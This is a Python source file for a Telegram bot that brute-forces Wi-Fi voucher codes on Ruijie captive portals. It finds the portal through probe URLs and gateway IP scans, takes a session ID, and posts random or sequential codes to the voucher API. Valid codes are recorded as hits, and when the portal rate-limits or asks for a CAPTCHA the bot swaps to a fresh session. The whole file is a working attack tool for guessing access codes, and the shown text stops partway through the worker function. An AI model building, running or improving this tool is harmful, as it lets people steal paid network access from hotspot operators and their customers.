#!/usr/bin/env python3
"""
Ruijie Voucher Scanner — Telegram Bot (built from zoenew.py)
"""

import os
import re
import html
import time
import json
import random
import asyncio
import socket
import sqlite3
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler
from dataclasses import dataclass
from urllib.parse import urlparse, parse_qs, urlencode

import aiohttp
from aiohttp import ClientTimeout, TCPConnector

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
)
from telegram.constants import ParseMode

UA = (
    "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
)

PORTAL = "portal-mm-as.ruijienetworks.com"
CLOUD_PORTAL = "portal-as.ruijienetworks.com"

VOUCHER_PATH = "/api/auth/voucher/?lang=en_US"
BALANCE_PATHS = [
    "/api/auth/balance/getBalance/",
    "/api/macc2/balance/getBalance/",
]

CODE_MODES = {
    "num": "012345678",
    "eng": "abcdefghijklmnopqrstuvwxyz",
    "mix": "abcdefghijklmnopqrstuvwxyz0123456789",
}

AUTO_REUSE = 1_000_000
AUTO_SLEEP = 1.0
AUTO_SESSION_COOLDOWN = 4.5
AUTO_REQUEST_LIMIT = 20
AUTO_REQUEST_PAUSE = 4.5
DEFAULT_WORKERS = 1
WORKERS_MIN = 1
WORKERS_MAX = 5

SESSION_POLL = 0.5
SESSION_FETCH_BACKOFF = 15.0

NET_CHECK_TIMEOUT = 2.0
NET_CHECK_INTERVAL = 2.0
NET_ERROR_THRESHOLD = 3

DB_FILE = "scanner_data.db"
STATE_FILE = "scanner_state.json"
HITS_FILE = "hits.txt"
TOKEN_FILE = "bot_token.txt"
ADMIN_FILE = "bot_admins.json"
MAX_LOGS = 60

PROBES = [
    "http://connectivitycheck.gstatic.com/generate_204",
    "http://captive.apple.com/hotspot-detect.html",
    "http://detectportal.firefox.com/success.txt",
    "http://www.msftconnecttest.com/connecttest.txt",
]

PROBE_DOMAINS = (
    "gstatic.com", "apple.com", "firefox.com",
    "msftconnecttest.com", "msftncsi.com",
)

RUIJIE_DOMAINS = (
    "portal-as.ruijienetworks.com",
    "portal-mm-as.ruijienetworks.com",
    "ruijienetworks.com",
)

KNOWN_GATEWAYS = [
    "172.0.10.1",
    "172.16.0.1",
    "172.16.10.1",
    "192.168.110.1",
    "192.168.10.1",
    "192.168.0.1",
    "192.168.1.1",
    "10.44.77.254",
    "10.0.0.1",
]
KNOWN_GATEWAY_PORTS = [None, 2060]
LOCAL_IP_RE = re.compile(r"^\d{1,3}(?:\.\d{1,3}){3}$")


def _run_web_server():
    port = int(os.environ.get("PORT", 8080))

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Bot alive")

        def log_message(self, format, *args):
            pass

    try:
        HTTPServer(("0.0.0.0", port), Handler).serve_forever()
    except Exception:
        pass


def start_web_server():
    threading.Thread(target=_run_web_server, daemon=True).start()


def get_bot_token() -> str:
    env_tok = os.environ.get("BOT_TOKEN", "").strip()
    if env_tok:
        return env_tok
    if os.path.exists(TOKEN_FILE):
        try:
            with open(TOKEN_FILE, "r", encoding="utf-8") as f:
                tok = f.read().strip()
                if tok:
                    return tok
        except Exception:
            pass
    tok = input("Enter Bot Token: ").strip()
    if not tok:
        raise SystemExit("Bot token cannot be empty.")
    with open(TOKEN_FILE, "w", encoding="utf-8") as f:
        f.write(tok)
    return tok


def load_admin_ids() -> set:
    admins = set()
    if os.path.exists(ADMIN_FILE):
        try:
            with open(ADMIN_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, list):
                    admins = {int(x) for x in data}
        except Exception:
            pass
    return admins


def save_admin_id(uid: int):
    admins = load_admin_ids()
    admins.add(int(uid))
    try:
        with open(ADMIN_FILE, "w", encoding="utf-8") as f:
            json.dump(sorted(admins), f)
    except Exception:
        pass


# ───────────────────────── Persistence ─────────────────────────

def init_db():
    try:
        conn = sqlite3.connect(DB_FILE, timeout=10)
        conn.execute('CREATE TABLE IF NOT EXISTS tried_codes (code TEXT PRIMARY KEY)')
        conn.commit()
        return conn
    except Exception:
        return None


def is_tried(conn, code):
    if conn is None:
        return False
    try:
        return conn.execute(
            "SELECT 1 FROM tried_codes WHERE code=?", (code,)
        ).fetchone() is not None
    except Exception:
        return False


def mark_tried(conn, code):
    if conn is None:
        return
    try:
        conn.execute("INSERT OR IGNORE INTO tried_codes (code) VALUES (?)", (code,))
        conn.commit()
    except Exception:
        pass


def load_state():
    try:
        with open(STATE_FILE) as f:
            return json.load(f)
    except Exception:
        return None


def save_state(mode_key, tested, hits):
    try:
        with open(STATE_FILE, "w") as f:
            json.dump({"mode": mode_key, "tested": tested, "hits": hits}, f)
    except Exception:
        pass


def clear_state():
    try:
        os.remove(STATE_FILE)
    except Exception:
        pass


# ───────────────────────── Helpers ─────────────────────────

def format_time(seconds):
    try:
        seconds = int(seconds)
        h = seconds // 3600
        m = (seconds % 3600) // 60
        s = seconds % 60
        return f"{h:02d}:{m:02d}:{s:02d}"
    except Exception:
        return "00:00:00"


def generate_code(mode, length):
    charset = CODE_MODES.get(mode, CODE_MODES["num"])
    return "".join(random.choice(charset) for _ in range(length))


def seq_next_code(code, charset):
    """Base-N increment: 000008 → 000010 (skip 9 in num mode)."""
    if not code:
        return None
    base = len(charset)
    try:
        chars = list(code)
        i = len(chars) - 1
        while i >= 0:
            idx = charset.index(chars[i]) + 1
            if idx < base:
                chars[i] = charset[idx]
                return "".join(chars)
            chars[i] = charset[0]
            i -= 1
    except ValueError:
        return None
    return None


def extract_session(value):
    if not value:
        return None
    try:
        value = html.unescape(value)
    except Exception:
        pass
    try:
        q = parse_qs(urlparse(value).query)
        for k, v in q.items():
            if k.lower() == "sessionid" and v:
                return v[0]
    except Exception:
        pass
    for pat in (
        r"[?&]sessionId=([A-Za-z0-9\-_.]+)",
        r"sessionId=([A-Za-z0-9\-_.]+)",
        r'"sessionId"\s*:\s*"([^"]+)"',
    ):
        try:
            m = re.search(pat, value, re.IGNORECASE)
            if m:
                return m.group(1)
        except Exception:
            continue
    return None


def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')


def reset_hits_file():
    try:
        if os.path.exists(HITS_FILE):
            os.remove(HITS_FILE)
    except Exception:
        pass


def save_hit(code, plan, ttl):
    try:
        now = time.strftime("%Y-%m-%d %H:%M:%S")
        with open(HITS_FILE, "a", encoding="utf-8") as f:
            f.write(f"[{now}] {code} | Plan: {plan} | TTL: {ttl}\n")
    except Exception:
        pass


# ───────────────────────── Network Health ─────────────────────────

def _get_gateway_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        parts = ip.split('.')
        parts[-1] = '1'
        return '.'.join(parts)
    except Exception:
        return "192.168.110.1"


async def is_network_up():
    candidates = [
        (_get_gateway_ip(), 80),
        ("1.1.1.1", 443),
        ("8.8.8.8", 53),
    ]
    for host, port in candidates:
        try:
            r, w = await asyncio.wait_for(
                asyncio.open_connection(host, port),
                timeout=NET_CHECK_TIMEOUT,
            )
            try:
                w.close()
                try:
                    await w.wait_closed()
                except Exception:
                    pass
            except Exception:
                pass
            return True
        except Exception:
            continue
    return False


async def _wait_for_network(state, pool):
    while not state.stop.is_set():
        if await is_network_up():
            state.log("[bold green]✓ network back — resuming scan[/bold green]")
            state.set_status("Active")
            pool.reset_backoff()
            return
        await asyncio.sleep(NET_CHECK_INTERVAL)


# ───────────────────────── Code Tracker ─────────────────────────

class CodeTracker:
    def __init__(self):
        self.conn = init_db()
        self.lock = asyncio.Lock()
        self.reserved = set()

    async def get_unique(self, mode, length, max_attempts=300):
        async with self.lock:
            for _ in range(max_attempts):
                code = generate_code(mode, length)
                if is_tried(self.conn, code) or code in self.reserved:
                    continue
                self.reserved.add(code)
                return code
            return None

    async def mark(self, code):
        async with self.lock:
            mark_tried(self.conn, code)
            self.reserved.discard(code)

    async def release(self, code):
        async with self.lock:
            self.reserved.discard(code)


# ───────────────────────── Portal helpers ─────────────────────────

def _short(url, n=88):
    return url if len(url) <= n else url[:n - 3] + "..."


def _is_real_portal(url):
    try:
        p = urlparse(url)
    except Exception:
        return False
    if not p.netloc:
        return False
    return not any(d in p.netloc for d in PROBE_DOMAINS)


def _is_ruijie(url):
    return any(d in url for d in RUIJIE_DOMAINS)


def _is_local_ip(host):
    return bool(LOCAL_IP_RE.match(host or ""))


def _extract_ruijie_from_html(html_text, base=""):
    for pat in (
        r"href=['\"]([^'\"]*wifidogAuth[^'\"]*)['\"]",
        r"href=['\"]([^'\"]*api/auth/wifidog[^'\"]*)['\"]",
        r'window\.location(?:\.href)?\s*=\s*[\'"]([^\'"]*wifidogAuth[^\'"]*)[\'"]',
        r'location\.href\s*=\s*[\'"]([^\'"]*wifidogAuth[^\'"]*)[\'"]',
    ):
        m = re.search(pat, html_text or "")
        if m:
            url = m.group(1)
            if url.startswith("/"):
                url = base.rstrip("/") + url
            if _is_ruijie(url) or "wifidogAuth" in url:
                return url
    return ""


# ───────────────────── pdata / gateway extraction ─────────────────────

def _extract_pdata(redirect_url):
    try:
        qs = parse_qs(urlparse(redirect_url).query)
        return qs.get("pdata", [""])[0] or ""
    except Exception:
        return ""


def _pdata_portal_url(redirect_url):
    pdata = _extract_pdata(redirect_url)
    if not pdata:
        return None
    try:
        inner = urlparse(pdata)
        if not inner.netloc:
            return None
        if _is_ruijie(inner.netloc):
            return pdata
        return f"http://{CLOUD_PORTAL}{inner.path}?{inner.query}"
    except Exception:
        return None


def _force_cloud_base(portal_url):
    try:
        p = urlparse(portal_url)
        host = p.netloc.split(":")[0]
        if _is_local_ip(host):
            return f"http://{CLOUD_PORTAL}"
        return f"{p.scheme}://{p.netloc}"
    except Exception:
        return f"http://{CLOUD_PORTAL}"


def _to_api_url(portal_url):
    try:
        parsed = urlparse(portal_url)
        host = parsed.netloc.split(":")[0]
        path = parsed.path
        qs = parse_qs(parsed.query, keep_blank_values=True)

        if "/auth/wifidogAuth/login" in path:
            path = path.replace("/auth/wifidogAuth/login/", "/api/auth/wifidog")
            path = path.replace("/auth/wifidogAuth/login", "/api/auth/wifidog")

        if _is_ruijie(host):
            new_netloc = parsed.netloc
        else:
            new_netloc = CLOUD_PORTAL

        if "stage" not in qs:
            qs["stage"] = ["portal"]

        ordered = [("stage", qs["stage"][0])]
        for k, vs in qs.items():
            if k == "stage":
                continue
            for v in vs:
                ordered.append((k, v))

        query = urlencode(ordered)
        return f"http://{new_netloc}{path}?{query}"
    except Exception:
        return portal_url


# ───────────────────────── Classifier ─────────────────────────

def classify_response(status_code, body):
    if not body:
        return "NETWORK_ERROR"
    if '"data":null' in body or '"data": null' in body:
        return "TLS_REJECT"

    if status_code == 200:
        try:
            data = json.loads(body)
            if isinstance(data, dict):
                if data.get("success") is True:
                    return "SUCCESS"
                if data.get("code") in (0, "0"):
                    return "SUCCESS"
                result = data.get("result")
                if isinstance(result, dict) and any(
                    k in result for k in ("remainingMinutes", "totalMinutes", "profileName")
                ):
                    return "SUCCESS"
        except (json.JSONDecodeError, TypeError):
            pass

    low = body.lower()
    if "request limited" in low or "too many requests" in low:
        return "RATE_LIMIT"
    if "captcha" in low:
        return "CAPTCHA_REQUIRED"
    if any(s in low for s in ("session expired", "invalid session",
                              "session invalid", "session timeout",
                              "session timed out", '"session":null')):
        return "SESSION_DEAD"
    if "expired" in low:
        return "EXPIRED"
    if any(s in low for s in ("invalid", "wrong", "not exist",
                              "not found", "voucher error")):
        return "INVALID"
    if status_code == 400:
        return "PARAMS_INVALID"
    if status_code in (401, 403):
        return "SESSION_DEAD"
    if status_code == 429:
        return "RATE_LIMIT"
    if status_code >= 500:
        return "NETWORK_ERROR"
    return "UNKNOWN"


# ───────────────────────── Rate Limiter ─────────────────────────

class RequestLimiter:
    def __init__(self, limit=250, pause=15.0):
        self.limit = limit
        self.pause = pause
        self.count = 0
        self.lock = asyncio.Lock()

    async def hit(self):
        async with self.lock:
            self.count += 1
            if self.count >= self.limit:
                await asyncio.sleep(self.pause)
                self.count = 0


# ───────────────────────── Client ─────────────────────────

class RuijieClient:
    def __init__(self):
        self.session = None

    async def __aenter__(self):
        connector = TCPConnector(ssl=False, limit=300, force_close=False)
        timeout = ClientTimeout(total=30, connect=10, sock_read=15)
        headers = {"User-Agent": UA, "Accept": "text/html,*/*;q=0.8"}
        self.session = aiohttp.ClientSession(
            headers=headers, timeout=timeout, connector=connector,
        )
        return self

    async def __aexit__(self, *args):
        if self.session:
            await self.session.close()
            self.session = None

    async def fetch_session_auto(self, log_cb=None):
        log = log_cb or (lambda m: None)

        portal_url = await self._catch_portal(log)
        if not portal_url:
            return None, None

        portal_base = _force_cloud_base(portal_url)

        sid = extract_session(portal_url)
        if sid:
            return portal_base, sid

        await asyncio.sleep(0.2)

        api_url = _to_api_url(portal_url)
        try:
            async with self.session.get(
                api_url, allow_redirects=True, ssl=False
            ) as r:
                r_text = await r.text()
                r_url = str(r.url)
        except Exception:
            return None, None

        sid = extract_session(r_url) or extract_session(r_text)
        if sid:
            return portal_base, sid

        m = re.search(
            r"(?:self|window|document)\.location(?:\.href)?"
            r"\s*=\s*['\"]([^'\"]+)['\"]",
            r_text,
        )
        if m:
            target = m.group(1)
            if target.startswith("/"):
                target = f"{portal_base}{target}"
            try:
                async with self.session.get(
                    target, allow_redirects=True, ssl=False
                ) as r2:
                    r2_text = await r2.text()
                    r2_url = str(r2.url)
                sid = extract_session(r2_url) or extract_session(r2_text)
                if sid:
                    return portal_base, sid
            except Exception:
                pass

        wifidog_url = _extract_ruijie_from_html(r_text, r_url)
        if wifidog_url:
            api_url2 = _to_api_url(wifidog_url)
            try:
                async with self.session.get(
                    api_url2, allow_redirects=True, ssl=False
                ) as r3:
                    r3_text = await r3.text()
                    r3_url = str(r3.url)
                sid = extract_session(r3_url) or extract_session(r3_text)
                if sid:
                    return portal_base, sid
            except Exception:
                pass

        return None, None

    async def _catch_portal(self, log):
        for fn in (self._catch_probe, self._catch_gateway, self._catch_intercept):
            try:
                p = await fn(log)
                if p:
                    return p
            except Exception:
                continue
        return None

    async def _catch_probe(self, log):
        log("[*] Probe generate_204...")
        for probe in PROBES:
            try:
                async with self.session.get(
                    probe, timeout=ClientTimeout(total=6),
                    allow_redirects=False, ssl=False,
                ) as r:
                    loc = r.headers.get("Location", "")
                    if loc:
                        if loc.startswith("/"):
                            p = urlparse(probe)
                            loc = f"{p.scheme}://{p.netloc}{loc}"
                        if _is_real_portal(loc):
                            cloud_url = _pdata_portal_url(loc)
                            if cloud_url:
                                log(f"[dim]  [+] pdata → {_short(cloud_url, 70)}[/dim]")
                                return cloud_url
                            log(f"[dim]  [+] redirect → {_short(loc, 70)}[/dim]")
                            return loc
                    if r.status == 204:
                        continue
                    if r.status == 200:
                        body = await r.text()
                        found = _extract_ruijie_from_html(body, str(r.url))
                        if found:
                            cloud_url = _pdata_portal_url(found)
                            if cloud_url:
                                log(f"[dim]  [+] HTML → {_short(cloud_url, 70)}[/dim]")
                                return cloud_url
                            log(f"[dim]  [+] HTML → {_short(found, 70)}[/dim]")
                            return found
            except Exception:
                continue

        for probe in PROBES:
            try:
                async with self.session.get(
                    probe, timeout=ClientTimeout(total=6),
                    allow_redirects=True, ssl=False,
                ) as r:
                    if r.status == 204:
                        continue
                    for h in r.history:
                        hloc = h.headers.get("Location", "")
                        if hloc:
                            if hloc.startswith("/"):
                                p = urlparse(probe)
                                hloc = f"{p.scheme}://{p.netloc}{hloc}"
                            if _is_real_portal(hloc):
                                cloud_url = _pdata_portal_url(hloc)
                                if cloud_url:
                                    log(f"[dim]  [+] history → {_short(cloud_url, 70)}[/dim]")
                                    return cloud_url
                    final = str(r.url)
                    if _is_real_portal(final) and r.history:
                        cloud_url = _pdata_portal_url(final)
                        if cloud_url:
                            log(f"[dim]  [+] follow → {_short(cloud_url, 70)}[/dim]")
                            return cloud_url
                        log(f"[dim]  [+] follow → {_short(final, 70)}[/dim]")
                        return final
            except Exception:
                continue
        return None

    async def _catch_gateway(self, log):
        log("[*] Gateway IP scan (port 2060 included)...")
        gateways = [_get_gateway_ip()] + KNOWN_GATEWAYS
        gateways = list(dict.fromkeys(gateways))

        for gw in gateways:
            for port in KNOWN_GATEWAY_PORTS:
                base = f"http://{gw}" if port is None else f"http://{gw}:{port}"
                url = base + "/"
                try:
                    async with self.session.get(
                        url, timeout=ClientTimeout(total=3),
                        allow_redirects=False, ssl=False,
                    ) as r:
                        loc = r.headers.get("Location", "")
                        if loc:
                            if loc.startswith("/"):
                                loc = f"{base}{loc}"
                            if _is_real_portal(loc):
                                cloud_url = _pdata_portal_url(loc)
                                if cloud_url:
                                    log(f"[dim]  [+] {url} → pdata {_short(cloud_url, 60)}[/dim]")
                                    return cloud_url
                                log(f"[dim]  [+] {url} redirect → {_short(loc, 60)}[/dim]")
                                return loc
                        if r.status == 200:
                            body = await r.text()
                            found = _extract_ruijie_from_html(body, url)
                            if found:
                                cloud_url = _pdata_portal_url(found)
                                if cloud_url:
                                    return cloud_url
                                return found
                            if "wifidog" in body.lower() or "ruijie" in body.lower():
                                return base + "/auth/wifidogAuth/login"
                except Exception:
                    continue
        return None

    async def _catch_intercept(self, log):
        log("[*] HTTP intercept...")
        for test in ("http://httpbin.org/get", "http://neverssl.com/",
                     "http://example.com/"):
            try:
                async with self.session.get(
                    test, timeout=ClientTimeout(total=6),
                    allow_redirects=False, ssl=False,
                ) as r:
                    loc = r.headers.get("Location", "")
                    if loc:
                        if loc.startswith("/"):
                            p = urlparse(test)
                            loc = f"{p.scheme}://{p.netloc}{loc}"
                        if _is_real_portal(loc):
                            cloud_url = _pdata_portal_url(loc)
                            if cloud_url:
                                return cloud_url
                            return loc
                    if r.status == 200:
                        body = await r.text()
                        found = _extract_ruijie_from_html(body, test)
                        if found:
                            cloud_url = _pdata_portal_url(found)
                            if cloud_url:
                                return cloud_url
                            return found
            except Exception:
                continue
        return None

    async def post_voucher(self, portal_base, session_id, code):
        url = f"{portal_base}{VOUCHER_PATH}"
        payload = {"accessCode": code, "sessionId": session_id,
                   "apiVersion": 1, "authCode": ""}
        headers = {"Content-Type": "application/json", "Origin": portal_base}
        try:
            r = await self.session.post(url, json=payload, headers=headers)
            text = await r.text()
            return classify_response(r.status, text), text, r.status
        except asyncio.TimeoutError:
            return "NETWORK_ERROR", "<timeout>", 0
        except aiohttp.ClientError as e:
            return "NETWORK_ERROR", str(e), 0

    async def get_balance(self, portal_base, session_id):
        for path in BALANCE_PATHS:
            try:
                r = await self.session.get(
                    portal_base + path + session_id,
                    headers={"x-requested-with": "XMLHttpRequest"},
                )
                data = await r.json(content_type=None)
                result = data.get("result")
                if result:
                    name = result.get("profileName", "Unknown")
                    mins = result.get("remainingMinutes",
                                      result.get("totalMinutes", 0))
                    try:
                        mins = int(mins)
                    except (ValueError, TypeError):
                        mins = 0
                    if mins <= 0:
                        return name, "Expired"
                    h, m = divmod(mins, 60)
                    return name, f"{h}h{m}m"
            except Exception:
                continue
        return "Unknown", "?"


# ───────────────────────── Session Pool ─────────────────────────

@dataclass
class SessionEntry:
    session_id: str
    portal_base: str
    max_reuse: int
    uses: int = 0


class SessionPool:
    def __init__(self, client,
                 default_reuse=AUTO_REUSE,
                 exhaust_cooldown=AUTO_SESSION_COOLDOWN,
                 log_cb=None):
        self.client = client
        self.default_reuse = default_reuse
        self.exhaust_cooldown = exhaust_cooldown
        self._entries = []
        self._lock = asyncio.Lock()
        self._fetch_lock = asyncio.Lock()
        self._next_retry = 0.0
        self._known_portal_base = None
        self.log_cb = log_cb or (lambda msg: None)

    async def _do_fetch(self):
        if self._known_portal_base:
            try:
                async with self.client.session.get(
                    self._known_portal_base + "/",
                    allow_redirects=True, ssl=False,
                ) as r:
                    text = await r.text()
                    final = str(r.url)
                sid = extract_session(final) or extract_session(text)
                if sid:
                    return SessionEntry(
                        sid, self._known_portal_base, self.default_reuse)
            except Exception:
                pass

        portal_base, sid = await self.client.fetch_session_auto(
            log_cb=lambda m: None)
        if sid and portal_base:
            self._known_portal_base = portal_base
            return SessionEntry(sid, portal_base, self.default_reuse)
        return None

    def _log_session(self, entry):
        sid = entry.session_id
        if len(sid) > 24:
            sid = sid[:10] + "…" + sid[-6:]
        self.log_cb(f"[green]✓ session: {sid}  @ {entry.portal_base}[/green]")

    def reset_backoff(self):
        self._next_retry = 0.0

    async def acquire(self):
        async with self._lock:
            if self._entries:
                entry = self._entries[0]
                entry.uses += 1
                return entry
        return await self._acquire_auto()

    async def _acquire_auto(self):
        if time.time() < self._next_retry:
            return None

        async with self._fetch_lock:
            async with self._lock:
                if self._entries:
                    entry = self._entries[0]
                    entry.uses += 1
                    return entry

            entry = await self._do_fetch()
            if entry is None:
                self._next_retry = time.time() + SESSION_FETCH_BACKOFF
                return None
            entry.uses = 1
            self._log_session(entry)
            async with self._lock:
                self._entries = [entry]
            return entry

    async def invalidate(self, session_id):
        async with self._lock:
            self._entries = [e for e in self._entries
                             if e.session_id != session_id]
            if not self._entries:
                self._next_retry = time.time() + self.exhaust_cooldown


# ───────────────────────── Scan State ─────────────────────────

class ScanState:
    def __init__(self, portal_label="", mode_name="", mode_key=""):
        self.portal_label = portal_label
        self.mode_name = mode_name
        self.mode_key = mode_key
        self.tested = 0
        self.hits = []
        self.logs = []
        self.current_code = "-"
        self.status = "Active"
        self.start_time = time.time()
        self.session_ok = False
        self.expired = 0
        self.stop = asyncio.Event()
        self._save_lock = asyncio.Lock()

    def snapshot(self):
        return {
            "mode": self.mode_name,
            "code": self.current_code,
            "tested": self.tested,
            "elapsed_sec": time.time() - self.start_time,
            "status": self.status,
            "hits": list(self.hits),
            "logs": list(self.logs),
            "portal": self.portal_label,
            "session_ok": self.session_ok,
        }

    def set_current(self, code):
        self.current_code = code

    def set_status(self, status):
        self.status = status

    def set_session(self, ok, portal=None):
        self.session_ok = ok
        if ok and portal:
            self.portal_label = portal

    def log(self, msg):
        now = time.strftime("%H:%M:%S")
        self.logs.append(f"[dim]{now}[/dim]  {msg}")
        if len(self.logs) > MAX_LOGS:
            self.logs = self.logs[-MAX_LOGS:]

    def record_hit(self, code, plan, ttl):
        now = time.strftime("%H:%M:%S")
        self.hits.append({"code": code, "time": now, "plan": plan, "ttl": ttl})
        self.tested += 1
        if ttl == "Expired":
            self.expired += 1
        self.log(f"[bold green]🎉 HIT → {code}  ({plan} · {ttl})[/bold green]")
        save_hit(code, plan, ttl)

    def record_miss(self):
        self.tested += 1

    async def save_async(self):
        if not self.mode_key:
            return
        async with self._save_lock:
            save_state(self.mode_key, self.tested, self.hits)


# ───────────────────────── Telegram Bot UI ─────────────────────────

user_sessions = {}


def get_us(uid: int) -> dict:
    if uid not in user_sessions:
        user_sessions[uid] = {
            "mode": "num",
            "length": 6,
            "workers": DEFAULT_WORKERS,
            "scan_kind": "random",
            "seq_start": None,
            "portal_url": None,
            "awaiting": None,
            "task": None,
            "scan_state": None,
            "dash_chat_id": None,
            "dash_msg_id": None,
        }
    return user_sessions[uid]


def _main_menu_kb():
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("Mode", callback_data="menu_mode"),
            InlineKeyboardButton("Length", callback_data="menu_length"),
        ],
        [
            InlineKeyboardButton("Scan Type", callback_data="menu_scantype"),
            InlineKeyboardButton("Workers", callback_data="menu_workers"),
        ],
        [
            InlineKeyboardButton("Custom Codes", callback_data="menu_custom"),
            InlineKeyboardButton("Probe Portal", callback_data="menu_probe"),
        ],
        [
            InlineKeyboardButton("Hits", callback_data="menu_hits"),
            InlineKeyboardButton("START SCAN", callback_data="start_scan"),
        ],
    ])


def _format_menu(us: dict) -> str:
    m = us["mode"].upper()
    l = us["length"]
    w = us["workers"]
    st = "SEQ" if us["scan_kind"] == "seq" else "RANDOM"
    portal = us["portal_url"] or "auto-detect"
    return (
        "🕷 <b>RoyalZoe Scanner Bot</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• Mode: <code>{m}</code>  |  Length: <code>{l}</code>\n"
        f"• Scan Type: <code>{st}</code>  |  Workers: <code>{w}</code>\n"
        f"• Portal: <code>{html.escape(portal[:45])}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "ရွေးချယ်ပြီး <b>START SCAN</b> နှိပ်ပါ။"
    )


def _format_dashboard(sc: ScanState, workers: int) -> str:
    elapsed = time.time() - sc.start_time
    rate = (sc.tested / elapsed) if elapsed > 0.5 else 0.0
    valid_hits = [h for h in sc.hits if h.get("ttl") != "Expired"]
    recent_hits = sc.hits[-6:]
    if recent_hits:
        hit_lines = "\n".join(
            f"  • <code>{html.escape(h['code'])}</code> — {html.escape(str(h.get('plan', '-')))} ({html.escape(str(h.get('ttl', '-')))})"
            for h in recent_hits
        )
    else:
        hit_lines = "  <i>No hits yet...</i>"

    last_log = re.sub(r"\[/?[^\]]+\]", "", sc.logs[-1]) if sc.logs else "waiting..."
    sess_txt = "OK" if sc.session_ok else "Waiting"

    return (
        "🕷 <b>SCANNER RUNNING</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"• Mode: <code>{html.escape(sc.mode_name)}</code>  |  Status: <b>{html.escape(sc.status)}</b>\n"
        f"• Current: <code>{html.escape(sc.current_code)}</code>\n"
        f"• Tested: <b>{sc.tested:,}</b>  |  Hits: <b>{len(valid_hits)}</b> ({len(sc.hits)} total)\n"
        f"• Speed: <code>{rate:.2f}/s</code>  |  Workers: <code>{workers}</code>\n"
        f"• Runtime: <code>{format_time(elapsed)}</code>  |  Session: <code>{sess_txt}</code>\n"
        f"• Portal: <code>{html.escape((sc.portal_label or 'auto')[:40])}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"<b>Recent Hits:</b>\n{hit_lines}\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"<code>{html.escape(last_log[-90:])}</code>"
    )


async def _dashboard_loop(context: ContextTypes.DEFAULT_TYPE, uid: int, sc: ScanState, workers: int):
    us = get_us(uid)
    while not sc.stop.is_set():
        try:
            if us["dash_chat_id"] and us["dash_msg_id"]:
                await context.bot.edit_message_text(
                    chat_id=us["dash_chat_id"],
                    message_id=us["dash_msg_id"],
                    text=_format_dashboard(sc, workers),
                    reply_markup=InlineKeyboardMarkup(
                        [[InlineKeyboardButton("STOP SCAN", callback_data="stop_scan")]]
                    ),
                    parse_mode=ParseMode.HTML,
                )
        except Exception:
            pass
        await asyncio.sleep(2.5)


async def _run_bot_scan(context: ContextTypes.DEFAULT_TYPE, uid: int, custom_codes=None):
    us = get_us(uid)
    mode = us["mode"]
    length = us["length"]
    workers = us["workers"]
    seq_start = us["seq_start"] if us["scan_kind"] == "seq" else None

    if custom_codes is not None:
        sc = ScanState(us["portal_url"] or "auto-detect", f"CUSTOM ({len(custom_codes)})")
    else:
        suffix = " SEQ" if seq_start else ""
        sc = ScanState(us["portal_url"] or "auto-detect", f"{mode.upper()} {length}{suffix}", f"{mode}_{length}")

    us["scan_state"] = sc
    dash_task = asyncio.create_task(_dashboard_loop(context, uid, sc, workers))

    try:
        async with RuijieClient() as client:
            pool = SessionPool(
                client,
                default_reuse=AUTO_REUSE,
                exhaust_cooldown=AUTO_SESSION_COOLDOWN,
                log_cb=sc.log,
            )
            limiter = RequestLimiter(AUTO_REQUEST_LIMIT, AUTO_REQUEST_PAUSE)

            if custom_codes is not None:
                queue = list(custom_codes)
                entry = None
                current_code = None
                while queue and not sc.stop.is_set():
                    if sc.status == "Offline":
                        await _wait_for_network(sc, pool)
                        continue
                    if current_code is None:
                        current_code = queue[0]
                        sc.set_current(current_code)
                    if entry is None:
                        entry = await pool.acquire()
                        if entry is None:
                            sc.set_session(False)
                            if not await is_network_up():
                                sc.set_status("Offline")
                                await _wait_for_network(sc, pool)
                                continue
                            await asyncio.sleep(SESSION_POLL)
                            continue
                        sc.set_session(True, entry.portal_base)
                    sc.set_status("Active")
                    await limiter.hit()
                    status, _, _ = await client.post_voucher(
                        entry.portal_base, entry.session_id, current_code
                    )
                    if status == "SUCCESS":
                        plan, ttl = await client.get_balance(entry.portal_base, entry.session_id)
                        queue.pop(0)
                        sc.record_hit(current_code, plan, ttl)
                        current_code = None
                        await asyncio.sleep(AUTO_SLEEP)
                    elif status in ("INVALID", "EXPIRED", "UNKNOWN"):
                        queue.pop(0)
                        sc.record_miss()
                        current_code = None
                        await asyncio.sleep(AUTO_SLEEP)
                    elif status == "NETWORK_ERROR":
                        if not await is_network_up():
                            sc.set_status("Offline")
                            await _wait_for_network(sc, pool)
                            continue
                        await asyncio.sleep(1.0)
                    elif status == "RATE_LIMIT":
                        sc.set_status("Limit")
                        await pool.invalidate(entry.session_id)
                        entry = None
                        await asyncio.sleep(15)
                        sc.set_status("Active")
                    elif status in ("SESSION_DEAD", "CAPTCHA_REQUIRED", "PARAMS_INVALID", "TLS_REJECT"):
                        await pool.invalidate(entry.session_id)
                        entry = None
            else:
                tracker = CodeTracker()
                charset = CODE_MODES.get(mode, CODE_MODES["num"])
                seq = {"next": seq_start} if seq_start else None
                seq_lock = asyncio.Lock()
                run_workers = 1 if seq is not None else workers

                async def get_next_code():
                    if seq is None:
                        return await tracker.get_unique(mode, length)
                    async with seq_lock:
                        while seq["next"] is not None:
                            c = seq["next"]
                            if not is_tried(tracker.conn, c):
                                return c
                            seq["next"] = seq_next_code(c, charset)
                        return None

                async def advance_seq(c):
                    if seq is None:
                        return
                    async with seq_lock:
                        if seq["next"] == c:
                            seq["next"] = seq_next_code(c, charset)

                async def worker_fn():
                    current_code = None
